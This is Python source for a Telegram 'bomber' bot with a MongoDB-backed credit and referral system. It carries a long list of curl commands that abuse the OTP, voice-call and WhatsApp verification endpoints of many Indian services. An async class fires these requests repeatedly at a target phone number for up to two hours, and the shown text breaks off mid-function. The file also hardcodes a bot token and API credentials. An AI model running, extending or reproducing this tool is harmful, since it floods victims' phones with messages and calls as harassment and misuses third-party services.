import os
import re
import time
import asyncio
import threading
from datetime import datetime
from typing import Dict, List, Optional

import aiohttp
from aiohttp import web
from pymongo import MongoClient, ASCENDING, DESCENDING
from telebot import TeleBot, types
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton

# ==================== CONFIGURATION ====================
BOT_TOKEN = os.environ.get("BOT_TOKEN", "9235999220:AAF4TPOGuuoUgqJ4tHVTmdS5rsqnbMJbZws")
API_ID = os.environ.get("API_ID", "34186270")
API_HASH = os.environ.get("API_HASH", "3e9e413e48101352dd2ac9912faf6ea3")
ADMIN_IDS = [8927308711]
CHANNEL_ID = "@Chirag_48776"
OWNER_USERNAME = "@Kya_Karoge_Jaanke_Laadle"
BRAND_NAME = "⧉ F F • G A M I N G • O N • F I R E ⧉"
DEV_NAME = "@Kya_Karoge_Jaanke_Laadle"

# MongoDB setup (set MONGO_URI in Render / environment variables)
MONGO_URI = os.environ.get("MONGO_URI", "mongodb://localhost:27017")
MONGO_DB_NAME = os.environ.get("MONGO_DB_NAME", "bomber_bot_db")

mongo_client: Optional[MongoClient] = None
db = None
users_col = None
bombs_col = None
referrals_col = None


# ==================== DATABASE FUNCTIONS (MONGODB) ====================
def init_db() -> bool:
    """Initialize MongoDB connection and collections/indexes safely."""
    global mongo_client, db, users_col, bombs_col, referrals_col
    try:
        mongo_client = MongoClient(MONGO_URI, serverSelectionTimeoutMS=5000)
        mongo_client.admin.command("ping")
        db = mongo_client[MONGO_DB_NAME]

        users_col = db["users"]
        bombs_col = db["bombs"]
        referrals_col = db["referrals"]

        users_col.create_index([("user_id", ASCENDING)], unique=True)
        bombs_col.create_index([("user_id", ASCENDING)])
        bombs_col.create_index([("is_active", ASCENDING)])
        referrals_col.create_index(
            [("referrer_id", ASCENDING), ("referred_id", ASCENDING)],
            unique=True,
        )
        print(f"✅ Connected to MongoDB ({MONGO_DB_NAME})")
        return True
    except Exception as e:
        print(f"⚠️ MongoDB connection warning: {e}")
        return False


def get_user(user_id: int) -> Optional[dict]:
    """Get user document by user_id."""
    if users_col is None:
        return None
    try:
        return users_col.find_one({"user_id": int(user_id)})
    except Exception:
        return None


def create_user(
    user_id: int,
    username: str,
    first_name: str,
    last_name: str = "",
    referred_by: Optional[int] = None,
):
    """Create new user if not already present."""
    if users_col is None:
        return
    try:
        users_col.update_one(
            {"user_id": int(user_id)},
            {
                "$setOnInsert": {
                    "user_id": int(user_id),
                    "username": username or "",
                    "first_name": first_name or "",
                    "last_name": last_name or "",
                    "credits": 2,
                    "referred_by": int(referred_by) if referred_by else None,
                    "join_date": datetime.utcnow(),
                    "is_approved": False,
                    "total_bombs": 0,
                    "last_bomb_time": None,
                }
            },
            upsert=True,
        )
    except Exception as e:
        print(f"⚠️ create_user error: {e}")


def update_user_credits(user_id: int, credits_change: int):
    """Increment or decrement user credits."""
    if users_col is None:
        return
    try:
        users_col.update_one(
            {"user_id": int(user_id)},
            {"$inc": {"credits": int(credits_change)}},
        )
    except Exception as e:
        print(f"⚠️ update_user_credits error: {e}")


def approve_user(user_id: int):
    """Approve user after joining channel."""
    if users_col is None:
        return
    try:
        users_col.update_one(
            {"user_id": int(user_id)},
            {"$set": {"is_approved": True}},
        )
    except Exception as e:
        print(f"⚠️ approve_user error: {e}")


def add_bomb_record(user_id: int, target_number: str) -> str:
    """Create a bomb session document and update user counters."""
    if bombs_col is None or users_col is None:
        return "0"
    try:
        now = datetime.utcnow()
        res = bombs_col.insert_one({
            "user_id": int(user_id),
            "target_number": str(target_number),
            "start_time": now,
            "end_time": None,
            "sms_sent": 0,
            "calls_made": 0,
            "whatsapp_sent": 0,
            "is_active": True,
        })
        users_col.update_one(
            {"user_id": int(user_id)},
            {
                "$inc": {"total_bombs": 1},
                "$set": {"last_bomb_time": now},
            },
        )
        return str(res.inserted_id)
    except Exception as e:
        print(f"⚠️ add_bomb_record error: {e}")
        return "0"


def update_bomb_stats(bomb_id: str, sms: int = 0, calls: int = 0, whatsapp: int = 0):
    """Update bomb statistics in MongoDB."""
    if bombs_col is None or not bomb_id or bomb_id == "0":
        return
    try:
        from bson import ObjectId
        bombs_col.update_one(
            {"_id": ObjectId(bomb_id)},
            {
                "$inc": {
                    "sms_sent": int(sms),
                    "calls_made": int(calls),
                    "whatsapp_sent": int(whatsapp),
                }
            },
        )
    except Exception:
        pass


def end_bomb(bomb_id: str):
    """Mark bomb session as completed/inactive."""
    if bombs_col is None or not bomb_id or bomb_id == "0":
        return
    try:
        from bson import ObjectId
        bombs_col.update_one(
            {"_id": ObjectId(bomb_id)},
            {"$set": {"end_time": datetime.utcnow(), "is_active": False}},
        )
    except Exception:
        pass


def get_bomb_stats(bomb_id: str) -> Optional[dict]:
    """Fetch current stats for a bomb session."""
    if bombs_col is None or not bomb_id or bomb_id == "0":
        return None
    try:
        from bson import ObjectId
        return bombs_col.find_one({"_id": ObjectId(bomb_id)})
    except Exception:
        return None


def add_referral(referrer_id: int, referred_id: int):
    """Add referral record if not exists."""
    if referrals_col is None:
        return
    try:
        referrals_col.update_one(
            {"referrer_id": int(referrer_id), "referred_id": int(referred_id)},
            {
                "$setOnInsert": {
                    "referrer_id": int(referrer_id),
                    "referred_id": int(referred_id),
                    "credit_claimed": False,
                    "referral_date": datetime.utcnow(),
                }
            },
            upsert=True,
        )
    except Exception:
        pass


def claim_referral_credit(referrer_id: int, referred_id: int):
    """Mark referral as claimed and credit referrer."""
    if referrals_col is None or users_col is None:
        return
    try:
        updated = referrals_col.update_one(
            {
                "referrer_id": int(referrer_id),
                "referred_id": int(referred_id),
                "credit_claimed": False,
            },
            {"$set": {"credit_claimed": True}},
        )
        if updated.modified_count > 0:
            users_col.update_one(
                {"user_id": int(referrer_id)},
                {"$inc": {"credits": 1}},
            )
    except Exception:
        pass


def get_all_users() -> List[dict]:
    """Return list of users sorted by join date."""
    if users_col is None:
        return []
    try:
        return list(users_col.find().sort("join_date", DESCENDING))
    except Exception:
        return []


# ==================== API PARSING ====================
RAW_APIS = r"""
# 📱 SMS - Trabol
curl -X GET 'http://www.trabol.com/web/download_mobile_apps?utf8=%E2%9C%93&subscription%5Bphone_number%5D={phone}'
# 📱 SMS - Country Delight
curl -X GET 'https://api.countrydelight.in/api/auth/new_request_otp/?format=json'
# 📱 SMS - Eka Care
curl -X GET 'https://auth.eka.care/auth/resend'
# 📱 SMS - Moglix
curl -X GET 'https://apinew.moglix.com/nodeApi/v1/login/sendOTP'
# 📱 SMS - Planet Fashion
curl -X GET 'https://www.planetfashion.in/login/resendOTP?isAjax=true'
# 📱 SMS - HealthKart
curl -X GET 'https://www.healthkart.com/veronica/user/validate/1/{phone}/signup?plt=1&st=1'
# 📞 Voice - MyJar Call
curl -X GET 'https://prod.myjar.app/v2/api/auth/sendOTP/call?phoneNumber={phone}'
# 📱 SMS - Unacademy
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://unacademy.com/api/v1/user/get_app_link/'
# 📱 SMS - PharmEasy
curl -X POST -H 'Content-Type: application/json' -d '{"contactNumber":"{phone}"}' 'https://pharmeasy.in/api/auth/requestOTP'
# 📱 SMS - Licious
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}","captcha_token":null}' 'https://www.licious.in/api/login/signup'
# 📱 SMS - PayRup
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://api.payrup.com/api/auth/otp/generate'
# 📱 SMS - MediBuddy
curl -X POST -H 'Content-Type: application/json' -d '{"source":"medibuddyInWeb","platform":"medibuddy","phonenumber":"{phone}","flow":"Retail-Login-Home-Flow","idealLoginFlow":false,"advertiserId":"5a6a5f90-6036-L8cf-9ffd-60eacff1f24d","mbUserId":null}' 'https://loginprod.medibuddy.in/unified-login/user/register'
# 📱 SMS - Cashify
curl -X GET -H 'Content-Type: application/json' 'https://www.cashify.in/api/cu01/v1/app-link?mn={phone}'
# 📱 SMS - OkCredit
curl -X GET 'https://web.okcredit.in/api/authn/v1.0/otp:request'
# 📱 SMS - Spencers
curl -X GET 'http://www.spencers.in/genOtp/genOTP.php'
# 📱 SMS - Naaptol
curl -X GET 'https://m.naaptol.com/faces/jsp/ajax/ajax.jsp'
# 📱 SMS - Sulekha
curl -X GET 'https://myaccount.sulekha.com/network/userauthv1.aspx'
# 📱 SMS - Savingo
curl -X POST 'http://www.savingo.in/includes/sms_app_url.php'
# 💬 WhatsApp - KPN Fresh
curl -X POST -H 'x-app-id: 66ef3594-1e51-4e15-87c5-05fc8208a20f' -H 'content-type: application/json; charset=UTF-8' -d '{"notification_channel":"WHATSAPP","phone_number":{"country_code":"+91","number":"{phone}"}}' 'https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=AND&version=3.2.6'
# 💬 WhatsApp - Jockey
curl -X GET 'https://www.jockey.in/apps/jotp/api/login/resend-otp/+91{phone}?whatsapp=true'
# 📱 SMS - Hungama OTP
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNo":"{phone}","countryCode":"+91","appCode":"un","messageId":"1","device":"web"}' 'https://communication.api.hungama.com/v1/communication/otp'
# 📱 SMS - Animall
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}","signupPlatform":"NATIVE_ANDROID"}' 'https://animall.in/zap/auth/login'
# 📱 SMS - Country Delight V2
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}","platform":"Android","mode":"new_user"}' 'https://api.countrydelight.in/api/v1/customer/requestOtp'
# 📱 SMS - Udaan V2
curl -X POST -H 'Content-Type: application/x-www-form-urlencoded;charset=UTF-8' -d 'mobile={phone}' 'https://auth.udaan.com/api/otp/send?client_id=udaan-v2'
# 📞 Voice - MagicBricks Call
curl -X GET 'https://api.magicbricks.com/bricks/verifyOnCall.html?mobile={phone}'
# Tata Capital Voice Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}","isOtpViaCallAtLogin":"true"}' 'https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice'
# Swiggy Call Verification
curl -X POST -H 'Content-Type: application/json; charset=utf-8' -d '{"mobile":"{phone}"}' 'https://profile.swiggy.com/api/v3/app/request_call_verification'
# Myntra Voice Call
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.myntra.com/gw/mobile-auth/voice-otp'
# Byjus SMS
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://api.byjus.com/v2/otp/send'
# Lending Plate
curl -X POST -H 'Content-Type: application/x-www-form-urlencoded; charset=UTF-8' -d 'mobiles={phone}&resend=Resend' 'https://lendingplate.com/api.php'
# GoKwik
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}","country":"in"}' 'https://gkx.gokwik.co/v3/gkstrict/auth/otp/send'
# Univest
curl -X GET 'https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={phone}'
# Smytten
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}","email":"test@example.com"}' 'https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode'
# ServeTel
curl -X POST -H 'Content-Type: application/x-www-form-urlencoded; charset=utf-8' -d 'mobile_number={phone}' 'https://api.servetel.in/v1/auth/otp'
# Tata Capital Business
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}","deviceOs":"Android","sourceName":"MitayeFaasleWebsite"}' 'https://businessloan.tatacapital.com/CLIPServices/otp/services/generateOtp'
# Housing.com
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}","country_url_name":"in"}' 'https://login.housing.com/api/v2/send-otp'
# Entri
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://entri.app/api/v3/users/check-phone/'
# A23 Games
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}","device_id":"android123","model":"Google,Android SDK built for x86,10"}' 'https://pfapi.a23games.in/a23user/signup_by_mobile_otp/v2'
# BigCash
curl -X GET -H 'Referer: https://www.bigcash.live/games/poker' 'https://www.bigcash.live/sendsms.php?mobile={phone}&ip=192.168.1.1'
# WorkIndia
curl -X GET 'https://api.workindia.in/api/candidate/profile/login/verify-number/?mobile_no={phone}&version_number=623'
# MamaEarth
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://auth.mamaearth.in/v1/auth/initiate-signup'
# Wellness Forever
curl -X POST -H 'Content-Type: application/x-www-form-urlencoded' -d 'method=firstRegisterApi&data={"customerMobile":"{phone}","generateOtp":"true"}' 'https://paalam.wellnessforever.in/crm/v2/firstRegisterCustomer'
# Swipe
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}","resend":true}' 'https://app.getswipe.in/api/user/mobile_login'
# AstroSage
curl -X GET 'https://vartaapi.astrosage.com/sdk/registerAS?operation_name=signup&countrycode=91&pkgname=com.ojassoft.astrosage&appversion=23.7&lang=en&deviceid=android123&regsource=AK_Varta%20user%20app&key=-787506999&phoneno={phone}'
# Amazon Pay SMS
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://pay.amazon.in/api/v1/otp'
# Amazon Pay Voice
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://pay.amazon.in/api/v2/auth/send-otp'
# Amazon Pay WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://pay.amazon.in/gw/login-register/v1/sendOTP'
# Myntra SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.myntra.com/gw/mobile-auth/otp/generate'
# Myntra WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://myntra.com/api/v1/auth/otpsend'
# Shopclues SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.shopclues.com/api/v1/otp'
# Shopclues Call
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://shopclues.com/v1/user/otplogin'
# Croma Call
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://croma.com/api/v2/auth/send-otp'
# Zivame Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://zivame.com/api/v2/auth/send-otp'
# Zomato SMS
curl -X POST -H 'Content-Type: application/x-www-form-urlencoded' -d 'phone={phone}' 'https://www.zomato.com/php/asyncLogin.php'
# Spencer Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://spencers.in/api/v2/login/sendotp'
# MobiKwik SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.mobikwik.com/otp'
# Ola WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://olacabs.com/api/v1/customers/sendOtp'
# OYO Voice
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}","country_code":"+91"}' 'https://www.oyorooms.com/api/pwa/generateotp'
# OYO WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://oyorooms.com/v1/user/otplogin'
# Vedantu WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://vedantu.com/v1/user/otplogin'
# Netflix Call
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://netflix.com/api/v2/auth/send-otp'
# Netflix WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://netflix.com/v1/user/otplogin'
# JioCinema SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.jiocinema.com/api/v1/otp'
# JioCinema Call
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://jiocinema.com/api/v2/login/sendotp'
# JioCinema WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://jiocinema.com/v1/user/otplogin'
# Voot SMS
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://www.voot.com/api/v1/otp'
# Voot Call
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://voot.com/api/v2/auth/send-otp'
# Voot WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://voot.com/v1/user/otplogin'
# MX Player SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.mxplayer.in/api/v1/otp'
# MX Player Call
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://mxplayer.in/api/v2/login/sendotp'
# MX Player WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://mxplayer.in/v1/user/otplogin'
# Spotify Call
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://spotify.com/api/v2/auth/send-otp'
# Spotify WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://spotify.com/v1/user/otplogin'
# Hungama Call
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://hungama.com/api/v2/auth/send-otp'
# Hungama WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://hungama.com/v1/user/otplogin'
# LinkedIn Call
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://linkedin.com/api/v2/auth/send-otp'
# LinkedIn WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://linkedin.com/v1/user/otplogin'
# Adda52 SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.adda52.com/api/v1/otp'
# Adda52 Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://adda52.com/api/v2/auth/send-otp'
# Adda52 WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://adda52.com/v1/user/otplogin'
# Sharekhan WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://sharekhan.com/v1/user/otplogin'
# Axis Direct SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.axisdirect.in/api/v1/otp'
# PNB MetLife Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://pnbmetlife.com/api/v2/auth/send-otp'
# PNB MetLife WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://pnbmetlife.com/v1/user/otplogin'
# Kotak Life Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://kotaklife.com/api/v2/login/sendotp'
# Kotak Life WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://kotaklife.com/v1/user/otplogin'
# CSB Bank Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://csb.co.in/api/v2/login/sendotp'
# CSB Bank WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://csb.co.in/v1/user/otplogin'
# JK Bank SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.jkbank.com/api/v1/otp'
# JK Bank Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://jkbank.com/api/v2/login/sendotp'
# Kerala Gramin Bank SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.keralagbank.com/api/v1/otp'
# Kerala Gramin Bank Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://keralagbank.com/api/v2/login/sendotp'
# Kerala Gramin Bank WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"phoneNumber":"{phone}"}' 'https://keralagbank.com/v1/user/otplogin'
# Airtel Thanks SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.airtel.in/thanks/api/v1/otp'
# Airtel Thanks Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://www.airtel.in/thanks/api/v1/voice-otp'
# Airtel Thanks WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://airtel.in/thanks/gw/login-register/v1/sendOTP'
# Jio WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://jio.com/gw/login-register/v1/sendOTP'
# Vi WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://myvi.in/gw/login-register/v1/sendOTP'
# Airtel DTH SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.airtel.in/dth/api/v1/otp'
# Airtel DTH Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://www.airtel.in/dth/api/v1/voice-otp'
# Airtel DTH WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://airtel.in/dth/gw/login-register/v1/sendOTP'
# Jio Fiber SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.jio.com/fiber/api/v1/otp'
# Jio Fiber Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://www.jio.com/fiber/api/v1/voice-otp'
# Jio Fiber WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://jio.com/fiber/gw/login-register/v1/sendOTP'
# Hathway WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://hathway.com/gw/login-register/v1/sendOTP'
# Indraprastha Gas SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.iglonline.net/api/v1/otp'
# Indraprastha Gas Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://www.iglonline.net/api/v1/voice-otp'
# Indraprastha Gas WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://iglonline.net/gw/login-register/v1/sendOTP'
# Bharat Gas SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.bharatgas.com/api/v1/otp'
# Bharat Gas Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://www.bharatgas.com/api/v1/voice-otp'
# Bharat Gas WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://bharatgas.com/gw/login-register/v1/sendOTP'
# Chennai Metro Water SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.chennaimetrowater.com/api/v1/otp'
# Chennai Metro Water Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://www.chennaimetrowater.com/api/v1/voice-otp'
# Chennai Metro Water WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://chennaimetrowater.com/gw/login-register/v1/sendOTP'
# Swachh Bharat SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://swachhbharatmission.gov.in/api/v1/otp'
# Swachh Bharat Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://swachhbharatmission.gov.in/api/v1/voice-otp'
# Swachh Bharat WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://swachhbharatmission.gov.in/gw/login-register/v1/sendOTP'
# PMAY SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://pmaymis.gov.in/api/v1/otp'
# PMAY Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://pmaymis.gov.in/api/v1/voice-otp'
# PMAY WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://pmaymis.gov.in/gw/login-register/v1/sendOTP'
# GST Portal WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://gst.gov.in/gw/login-register/v1/sendOTP'
# PAN Card SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.protean-tinpan.com/api/v1/otp'
# PAN Card Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://www.protean-tinpan.com/api/v1/voice-otp'
# PAN Card WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://protean-tinpan.com/gw/login-register/v1/sendOTP'
# NIC SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://www.nic.in/api/v1/otp'
# NIC Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://www.nic.in/api/v1/voice-otp'
# CPGRAMS SMS
curl -X POST -H 'Content-Type: application/json' -d '{"mobile":"{phone}"}' 'https://pgportal.gov.in/api/v1/otp'
# CPGRAMS Call
curl -X POST -H 'Content-Type: application/json' -d '{"phone":"{phone}"}' 'https://pgportal.gov.in/api/v1/voice-otp'
# SpiceJet WhatsApp
curl -X POST -H 'Content-Type: application/json' -d '{"mobileNumber":"{phone}"}' 'https://spicejet.com/gw/login-register/v1/sendOTP'
# PenPencil
curl -X POST -H 'content-type: application/json; charset=utf-8' -d '{"organizationId":"5eb393ee95fab7468a79d189","mobile":"{phone}"}' 'https://api.penpencil.co/v1/users/resend-otp?smsType=1'
# NoBroker
curl -X POST -H 'Content-Type: application/x-www-form-urlencoded' -H 'origin: https://www.nobroker.in' -H 'referer: https://www.nobroker.in/' -H 'User-Agent: Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Mobile Safari/537.36' -d 'phone={phone}&countryCode=IN' 'https://www.nobroker.in/api/v3/account/otp/send'
# KPN Fresh WEB
curl -X POST -H 'content-type: application/json' -H 'x-app-id: d7547338-c70e-4130-82e3-1af74eda6797' -H 'user-agent: Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Mobile Safari/537.36' -H 'origin: https://www.kpnfresh.com' -H 'referer: https://www.kpnfresh.com/' -d '{"phone_number":{"number":"{phone}","country_code":"+91"}}' 'https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB&version=1.0.0'
"""


def parse_curl_apis(raw_text: str) -> List[Dict]:
    """Parse raw curl commands into API dicts."""
    apis = []
    lines = raw_text.strip().splitlines()
    i = 0
    while i < len(lines):
        line = lines[i].strip()
        if line.startswith("#"):
            name = line[1:].strip()
            i += 1
            curl_parts = []
            while i < len(lines) and not lines[i].strip().startswith("#"):
                cleaned = lines[i].strip()
                if cleaned:
                    curl_parts.append(cleaned)
                i += 1

            if not curl_parts:
                continue

            curl_cmd = " ".join(curl_parts)

            method = "GET"
            parts = curl_cmd.split()
            for idx, part in enumerate(parts):
                if part == "-X" and idx + 1 < len(parts):
                    method = parts[idx + 1].upper()
                    break

            all_urls = re.findall(r"https?://[^\s\"'<>]+", curl_cmd)
            url = all_urls[-1] if all_urls else ""
            if not url:
                continue

            headers = {}
            for key, value in re.findall(r"-H '([^:]+):\s*([^']+)'", curl_cmd):
                headers[key.strip()] = value.strip()
            for key, value in re.findall(r'-H "([^:]+):\s*([^"]+)"', curl_cmd):
                headers[key.strip()] = value.strip()

            data = None
            dm = re.search(r"-d '([^']+)'", curl_cmd)
            if dm:
                data = dm.group(1)
            else:
                dm = re.search(r'-d "([^"]+)"', curl_cmd)
                if dm:
                    data = dm.group(1)

            category = "sms"
            name_lower = name.lower()
            if "voice" in name_lower or "call" in name_lower:
                category = "voice"
            elif "whatsapp" in name_lower:
                category = "whatsapp"

            apis.append({
                "name": name,
                "url": url,
                "method": method,
                "headers": headers,
                "data": data,
                "category": category,
            })
        else:
            i += 1
    return apis


parsed_apis = parse_curl_apis(RAW_APIS)
SMS_APIS = [api for api in parsed_apis if api["category"] == "sms"]
VOICE_APIS = [api for api in parsed_apis if api["category"] == "voice"]
WHATSAPP_APIS = [api for api in parsed_apis if api["category"] == "whatsapp"]
ALL_APIS = parsed_apis


# ==================== BOMBER CLASS ====================
class SMSBomber:
    def __init__(self):
        self.stats_lock = threading.Lock()
        self.stop_events: Dict[int, threading.Event] = {}

    async def send_request(self, session: aiohttp.ClientSession, api: Dict, phone: str):
        """Send a single request asynchronously."""
        try:
            url = api["url"].replace("{phone}", phone) if "{phone}" in api["url"] else api["url"]
            data = api["data"].replace("{phone}", phone) if (api["data"] and "{phone}" in api["data"]) else api["data"]
            headers = api.get("headers", {})
            timeout_obj = aiohttp.ClientTimeout(total=15)

            if api["method"] == "GET":
                async with session.get(url, headers=headers, timeout=timeout_obj) as resp:
                    return resp.status
            else:
                async with session.post(url, data=data, headers=headers, timeout=timeout_obj) as resp:
                    return resp.status
        except Exception:
            return None

    async def _bomb_voice(
        self,
        session: aiohttp.ClientSession,
        apis: List[Dict],
        phone: str,
        bomb_id: str,
        stop_event: threading.Event,
        start_time: float,
    ):
        max_duration = 7200
        while not stop_event.is_set() and (time.time() - start_time) < max_duration:
            try:
                tasks = [self.send_request(session, api, phone) for api in apis]
                if tasks:
                    results = await asyncio.gather(*tasks, return_exceptions=True)
                    successful = sum(1 for r in results if isinstance(r, int) and r < 400)
                    if successful > 0:
                        with self.stats_lock:
                            update_bomb_stats(bomb_id, calls=successful)
                await asyncio.sleep(0)
            except Exception:
